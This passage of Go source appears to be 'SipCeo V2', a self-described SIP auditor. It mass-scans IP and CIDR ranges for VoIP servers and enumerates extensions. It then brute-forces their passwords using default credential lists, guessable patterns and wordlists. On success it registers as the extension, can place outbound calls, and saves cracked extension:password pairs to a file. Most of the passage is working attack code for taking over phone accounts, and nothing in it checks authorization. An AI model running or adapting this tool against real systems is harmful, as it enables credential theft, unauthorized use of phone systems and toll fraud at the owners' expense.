		if p, err := strconv.Atoi(parts[1]); err == nil {
			port = p
		}
	}
	if len(parts) >= 3 {
		protocol = strings.ToLower(parts[2])
	}

	// Check if it's a domain (no dots = likely domain for SRV)
	if net.ParseIP(host) == nil && !strings.Contains(host, "-") {
		srvTargets := discoverSRV(host)
		if len(srvTargets) > 0 {
			return srvTargets
		}
	}

	return []Target{{Host: host, Port: port, Protocol: protocol}}
}

func parseCIDR(line string) []Target {
	cfg := getConfig()
	parts := strings.Split(line, ":")
	cidr := parts[0]
	port := 5060
	if len(parts) >= 2 {
		port, _ = strconv.Atoi(parts[1])
	}

	_, network, err := net.ParseCIDR(cidr)
	if err != nil {
		return nil
	}

	var targets []Target
	for ip := network.IP.Mask(network.Mask); network.Contains(ip); incrementIP(ip) {
		targets = append(targets, Target{
			Host:     ip.String(),
			Port:     port,
			Protocol: cfg.Transport,
		})
	}

	// Remove network and broadcast addresses
	if len(targets) > 2 {
		targets = targets[1 : len(targets)-1]
	}

	return targets
}

func parseRange(line string) []Target {
	cfg := getConfig()
	re := regexp.MustCompile(`(\d+\.\d+\.\d+\.)(\d+)-(\d+):?(\d*)`)
	m := re.FindStringSubmatch(line)
	if len(m) < 4 {
		return nil
	}

	prefix := m[1]
	start, _ := strconv.Atoi(m[2])
	end, _ := strconv.Atoi(m[3])
	port := 5060
	if len(m) >= 5 && m[4] != "" {
		port, _ = strconv.Atoi(m[4])
	}

	var targets []Target
	for i := start; i <= end; i++ {
		targets = append(targets, Target{
			Host:     fmt.Sprintf("%s%d", prefix, i),
			Port:     port,
			Protocol: cfg.Transport,
		})
	}
	return targets
}

func incrementIP(ip net.IP) {
	for j := len(ip) - 1; j >= 0; j-- {
		ip[j]++
		if ip[j] > 0 {
			break
		}
	}
}

// ============================================================================
// 13. RESULT CLASSIFIER + OUTPUT FILES
// ============================================================================

type AuditResult struct {
	Target      Target
	Discovery   *DiscoveryResult
	Extensions  []EnumResult
	Sessions    []RegisteredSession
	CallResults []CallTestResult
	Vulns       []VulnResult
}

func saveRegisteredSessions(sessions []RegisteredSession) {
	f, err := os.OpenFile("registered_sessions.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, s := range sessions {
		fmt.Fprintf(f, "%s:%d:%s:%s:%s:%s\n",
			s.Server, s.Port, s.Extension, s.Password, s.ExploitType, s.Transport)
	}
}

func saveCallResults(results []CallTestResult) {
	f, err := os.OpenFile("call_results.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, r := range results {
		fmt.Fprintf(f, "%s:%d:%s:%s:%d:%s\n",
			r.Session.Server, r.Session.Port, r.Session.Extension,
			r.Destination, r.StatusCode, r.Reason)
	}
}

func saveVulnerabilities(vulns []VulnResult) {
	f, err := os.OpenFile("vulnerabilities.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, v := range vulns {
		fmt.Fprintf(f, "%s:%d:%s:%s\n", v.Server, v.Port, v.VulnType, v.Severity)
	}
}

func saveEnumeratedExtensions(host string, port int, results []EnumResult) {
	f, err := os.OpenFile("enumerated_extensions.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, r := range results {
		if r.Status == "EXISTS" || r.Status == "OPEN" {
			fmt.Fprintf(f, "%s:%d:%s:%.2f:%s\n",
				host, port, r.Extension, r.Confidence, strings.Join(r.Methods, "+"))
		}
	}
}

// ============================================================================
// 14. WORKER POOL + MAIN AUDIT LOGIC
// ============================================================================

// Global stats (atomic for thread safety)
var stats struct {
	extensionsFound  int64
	registered       int64
	callsSuccessful  int64
	vulnsFound       int64
	totalTargets     int64
	processedTargets int64
}

// SSE event broadcasting — supports multiple clients
var sseBroadcaster = NewSSEBroadcaster()

type SSEEvent struct {
	Type    string `json:"type"`
	Message string `json:"message"`
	Data    string `json:"data,omitempty"`
}

type SSEBroadcaster struct {
	clients map[chan SSEEvent]bool
	mu      sync.RWMutex
}

func NewSSEBroadcaster() *SSEBroadcaster {
	return &SSEBroadcaster{
		clients: make(map[chan SSEEvent]bool),
	}
}

func (b *SSEBroadcaster) Subscribe() chan SSEEvent {
	ch := make(chan SSEEvent, 100)
	b.mu.Lock()
	b.clients[ch] = true
	b.mu.Unlock()
	return ch
}

func (b *SSEBroadcaster) Unsubscribe(ch chan SSEEvent) {
	b.mu.Lock()
	delete(b.clients, ch)
	close(ch)
	b.mu.Unlock()
}

func (b *SSEBroadcaster) Broadcast(event SSEEvent) {
	b.mu.RLock()
	defer b.mu.RUnlock()

	for ch := range b.clients {
		select {
		case ch <- event:
		default:
			// Client too slow, skip
		}
	}
}

func emitSSE(eventType, message string) {
	sseBroadcaster.Broadcast(SSEEvent{Type: eventType, Message: message})
	if isCLI {
		fmt.Println(message)
	}
}

func auditTarget(target Target) *AuditResult {
	result := &AuditResult{Target: target}
	cfg := getConfig()
	processed := atomic.AddInt64(&stats.processedTargets, 1)
	total := atomic.LoadInt64(&stats.totalTargets)
	pct := float64(processed) / float64(total) * 100

	emitSSE("info", fmt.Sprintf("[%d/%d %.1f%%] Scanning %s:%d (%s)",
		processed, total, pct, target.Host, target.Port, target.Protocol))

	// Phase 1: Fast Discovery (short timeout — skip dead hosts quickly)
	discoveryTimeout := 3 * time.Second
	transport, err := createTransport(target.Host, target.Port, target.Protocol)
	if err != nil {
		emitSSE("error", fmt.Sprintf("[SKIP] %s:%d unreachable: %s", target.Host, target.Port, err))
		return result
	}

	uri := fmt.Sprintf("sip:%s:%d", target.Host, target.Port)
	optReq := &SIPRequest{
		Method:     "OPTIONS",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:scanner@sipcheck>;tag=%s", generateTag()),
		To:         fmt.Sprintf("<sip:%s:%d>", target.Host, target.Port),
		Via:        makeVia(transport.Protocol()),
	}

	raw, err := sendAndReceive(transport, buildSIPRequest(optReq), discoveryTimeout)
	transport.Close()

	if err != nil {
		emitSSE("error", fmt.Sprintf("[SKIP] %s:%d no SIP response (%.0fs)", target.Host, target.Port, discoveryTimeout.Seconds()))
		return result
	}

	resp := parseSIPResponse(raw)
	discovery := &DiscoveryResult{
		Server:    target.Host,
		Port:      target.Port,
		Transport: target.Protocol,
	}

	for _, key := range []string{"Server", "server", "User-Agent", "user-agent"} {
		if val, ok := resp.Headers[key]; ok {
			discovery.ServerBanner = val
			break
		}
	}
	for _, key := range []string{"Allow", "allow"} {
		if val, ok := resp.Headers[key]; ok {
			discovery.AllowMethods = strings.Split(val, ",")
			for i := range discovery.AllowMethods {
				discovery.AllowMethods[i] = strings.TrimSpace(discovery.AllowMethods[i])
			}
			break
		}
	}

	discovery.ServerType = identifyServer(discovery.ServerBanner)
	if profile, ok := serverProfiles[discovery.ServerType]; ok {
		discovery.Profile = profile
	} else {
		discovery.Profile = serverProfiles["generic"]
	}

	result.Discovery = discovery
	cache.set(fmt.Sprintf("%s:%d", target.Host, target.Port), discovery)

	emitSSE("info", fmt.Sprintf("[+] %s:%d alive — %s (%s)", target.Host, target.Port, discovery.ServerBanner, discovery.ServerType))

	// Determine extension range
	extFrom := cfg.ExtRangeFrom
	extTo := cfg.ExtRangeTo
	if extFrom == 0 {
		extFrom = discovery.Profile.Range[0]
	}
	if extTo == 0 {
		extTo = discovery.Profile.Range[1]
	}

	mode := cfg.Mode

	// Phase 2: Concurrent Enumeration (use REGISTER-only for speed on large ranges)
	if mode == "full" || mode == "enumerate" {
		totalExts := extTo - extFrom + 1
		emitSSE("info", fmt.Sprintf("[*] %s:%d enumerating %d extensions (%d-%d)",
			target.Host, target.Port, totalExts, extFrom, extTo))

		// Use concurrent enumeration with worker goroutines
		enumWorkers := 10
		if totalExts < 100 {
			enumWorkers = 3
		}

		extCh := make(chan int, totalExts)
		var enumMu sync.Mutex
		var enumWg sync.WaitGroup

		for i := 0; i < enumWorkers; i++ {
			enumWg.Add(1)
			go func() {
				defer enumWg.Done()
				for ext := range extCh {
					extStr := strconv.Itoa(ext)

					// For large ranges: use REGISTER-only (fast)
					// For small ranges: use full 5-method correlation
					var enumResult EnumResult
					if totalExts > 200 {
						enumEngine := NewEnumEngine(target.Host, target.Port, target.Protocol)
						status, conf := enumEngine.enumRegister(extStr)
						enumResult = EnumResult{
							Extension:  extStr,
							Status:     status,
							Confidence: conf,
							Methods:    []string{"REGISTER"},
						}
					} else {
						enumEngine := NewEnumEngine(target.Host, target.Port, target.Protocol)
						enumResult = enumEngine.enumerateExtension(extStr)
					}

					if enumResult.Status == "EXISTS" || enumResult.Status == "OPEN" {
						enumMu.Lock()
						result.Extensions = append(result.Extensions, enumResult)
						enumMu.Unlock()
						atomic.AddInt64(&stats.extensionsFound, 1)

						tag := "[FOUND]"
						if enumResult.Status == "OPEN" {
							tag = "[OPEN]"
						}
						emitSSE("found", fmt.Sprintf("%s %s:%d ext=%s (%.0f%% via %s)",
							tag, target.Host, target.Port, extStr,
							enumResult.Confidence*100, strings.Join(enumResult.Methods, "+")))
					}
				}
			}()
		}

		for ext := extFrom; ext <= extTo; ext++ {
			extCh <- ext
		}
		close(extCh)
		enumWg.Wait()

		saveEnumeratedExtensions(target.Host, target.Port, result.Extensions)
		emitSSE("info", fmt.Sprintf("[*] %s:%d enumeration done — %d extensions found",
			target.Host, target.Port, len(result.Extensions)))
	}

	if mode == "enumerate" {
		return result
	}

	// Phase 3: Credential Testing (only on found extensions — much faster)
	if mode == "full" || mode == "crack" {
		var extensionsToTest []string
		if mode == "crack" {
			for ext := extFrom; ext <= extTo; ext++ {
				extensionsToTest = append(extensionsToTest, strconv.Itoa(ext))
			}
		} else {
			for _, er := range result.Extensions {
				extensionsToTest = append(extensionsToTest, er.Extension)
			}
		}

		if len(extensionsToTest) == 0 {
			emitSSE("info", fmt.Sprintf("[*] %s:%d no extensions to crack, skipping", target.Host, target.Port))
			return result
		}

		emitSSE("info", fmt.Sprintf("[*] %s:%d cracking %d extensions", target.Host, target.Port, len(extensionsToTest)))

		vulnChecked := false
		userWordlist := loadWordlist(cfg.WordlistFile)

		for _, ext := range extensionsToTest {
			// Use ONLY server-aware default creds first (fast), then expand
			passwords := []string{}

			// Priority 1: Server-specific defaults (most likely to hit)
			if creds, ok := serverDefaultPasswords[discovery.ServerType]; ok {
				for _, p := range creds {
					passwords = append(passwords, expandTemplate(p, ext))
				}
			}
			if discovery.ServerType != "generic" {
				for _, p := range serverDefaultPasswords["generic"] {
					passwords = append(passwords, expandTemplate(p, ext))
				}
			}

			// Priority 2: Quick patterns
			passwords = append(passwords, ext, ext+"1234", "1234"+ext, "password", "admin", "")
			if len(userWordlist) > 0 {
				passwords = append(passwords, userWordlist...)
			}
			passwords = dedup(passwords)

			// Try default creds with just the extension as username first
			found := false
			quickUsers := []string{ext, "sip:" + ext, "user" + ext}

			for _, user := range quickUsers {
				if found {
					break
				}
				for _, pass := range passwords {
					session, challenge := tryRegister(target.Host, target.Port, target.Protocol, ext, user, pass)
					if session != nil {
						result.Sessions = append(result.Sessions, *session)
						atomic.AddInt64(&stats.registered, 1)
						emitSSE("success", fmt.Sprintf("[REGISTERED] %s:%d ext=%s user=%s pass=%s exploit=%s",
							target.Host, target.Port, ext, user, pass, session.ExploitType))

						if cfg.TestCallNumber != "" {
							callResult := placeTestCall(session, cfg.TestCallNumber)
							if callResult != nil {
								result.CallResults = append(result.CallResults, *callResult)
								if callResult.Success {
									atomic.AddInt64(&stats.callsSuccessful, 1)
									emitSSE("call", fmt.Sprintf("[CALL_OK] %s->%s status=%d %s",
										ext, cfg.TestCallNumber, callResult.StatusCode, callResult.Reason))
								}
							}
						}
						found = true
						break
					}

					// Vuln scan once per target
					if !vulnChecked && challenge != nil {
						vulnChecked = true
						vulnEngine := NewVulnEngine(target.Host, target.Port, target.Protocol)
						vulns := vulnEngine.runVulnScan(ext, challenge, discovery.ServerBanner)
						for _, vuln := range vulns {
							result.Vulns = append(result.Vulns, vuln)
							atomic.AddInt64(&stats.vulnsFound, 1)
							emitSSE("vuln", fmt.Sprintf("[VULN] %s:%d %s severity=%s: %s",
								target.Host, target.Port, vuln.VulnType, vuln.Severity, vuln.Details))
						}
					}
				}
			}
		}

		saveRegisteredSessions(result.Sessions)
		saveCallResults(result.CallResults)
		saveVulnerabilities(result.Vulns)
	}

	return result
}

func loadConfig() Config {
	cfg := defaultConfig

	data, err := os.ReadFile("config.json")
	if err != nil {
		return cfg
	}

	_ = json.Unmarshal(data, &cfg)
	if cfg.Threads == 0 {
		cfg.Threads = 10
	}
	if cfg.Timeout == 0 {
		cfg.Timeout = 15
	}
	if cfg.Transport == "" {
		cfg.Transport = "udp"
	}
	if cfg.MaxRetries == 0 {
		cfg.MaxRetries = 3
	}
	return cfg
}

func main() {
	setConfig(loadConfig())

	// Check for CLI mode
	if len(os.Args) > 1 {
		switch os.Args[1] {
		case "scan":
			runCLIScan()
			return
		case "web":
			port := "8899"
			if len(os.Args) > 2 {
				port = os.Args[2]
			}
			startWebUI(port)
			return
		case "version":
			fmt.Println("SipCeo V2 — SIP Security Auditor")
			fmt.Println("Version: 2.0.0")
			fmt.Println("Local IP:", localIP)
			return
		default:
			fmt.Println("Usage: sipceo [scan|web|version]")
			fmt.Println("  scan  - Run audit from CLI using config.json")
			fmt.Println("  web   - Start WebUI (default port 8899)")
			return
		}
	}

	// Default: start WebUI
	fmt.Println("╔═══════════════════════════════════════╗")
	fmt.Println("║       SipCeo V2 — SIP Auditor        ║")
	fmt.Println("║   SIP/VoIP Security Testing Tool      ║")
	fmt.Println("╚═══════════════════════════════════════╝")
	fmt.Println()
	startWebUI("8899")
}

func runCLIScan() {
	isCLI = true
	cfg := getConfig()

	fmt.Println("╔═══════════════════════════════════════╗")
	fmt.Println("║       SipCeo V2 — SIP Auditor        ║")
	fmt.Println("╚═══════════════════════════════════════╝")
	fmt.Printf("[*] Config: timeout=%ds, threads=%d, mode=%s, ext=%d-%d\n",
		cfg.Timeout, cfg.Threads, cfg.Mode, cfg.ExtRangeFrom, cfg.ExtRangeTo)
	fmt.Printf("[*] Loading targets from %s...\n", cfg.TargetsFile)

	targets, err := parseTargets(cfg.TargetsFile)
	if err != nil {
		log.Fatalf("Error loading targets: %v", err)
	}

	stats.totalTargets = int64(len(targets))
	fmt.Printf("[*] Loaded %d targets\n", len(targets))

	startTime := time.Now()

	// Progress ticker — prints stats every 30 seconds
	done := make(chan struct{})
	go func() {
		ticker := time.NewTicker(30 * time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-done:
				return
			case <-ticker.C:
				p := atomic.LoadInt64(&stats.processedTargets)
				t := atomic.LoadInt64(&stats.totalTargets)
				elapsed := time.Since(startTime)
				rate := float64(p) / elapsed.Seconds()
				remaining := time.Duration(0)
				if rate > 0 {
					remaining = time.Duration(float64(t-p)/rate) * time.Second
				}
				fmt.Printf("\n[PROGRESS] %d/%d targets (%.1f%%) | %.1f targets/sec | ETA: %s\n",
					p, t, float64(p)/float64(t)*100, rate,
					remaining.Round(time.Second))
				fmt.Printf("           Found: %d ext, %d registered, %d vulns, %d calls\n",
					atomic.LoadInt64(&stats.extensionsFound),
					atomic.LoadInt64(&stats.registered),
					atomic.LoadInt64(&stats.vulnsFound),
					atomic.LoadInt64(&stats.callsSuccessful))
			}
		}
	}()

	// Worker pool
	targetCh := make(chan Target, cfg.Threads*2)
	var wg sync.WaitGroup

	for i := 0; i < cfg.Threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range targetCh {
				auditTarget(t)
			}
		}()
	}

	for _, t := range targets {
		targetCh <- t
	}
	close(targetCh)

	wg.Wait()
	close(done)

	elapsed := time.Since(startTime)
	fmt.Printf("\n╔═══════════════════════════════════════╗\n")
	fmt.Printf("║          SCAN COMPLETE                ║\n")
	fmt.Printf("╚═══════════════════════════════════════╝\n")
	fmt.Printf("  Duration:         %s\n", elapsed.Round(time.Second))
	fmt.Printf("  Targets Scanned:  %d\n", atomic.LoadInt64(&stats.processedTargets))
	fmt.Printf("  Extensions Found: %d\n", atomic.LoadInt64(&stats.extensionsFound))
	fmt.Printf("  Registered:       %d\n", atomic.LoadInt64(&stats.registered))
	fmt.Printf("  Calls OK:         %d\n", atomic.LoadInt64(&stats.callsSuccessful))
	fmt.Printf("  Vulnerabilities:  %d\n", atomic.LoadInt64(&stats.vulnsFound))
	fmt.Printf("  Rate:             %.1f targets/sec\n", float64(atomic.LoadInt64(&stats.processedTargets))/elapsed.Seconds())
}
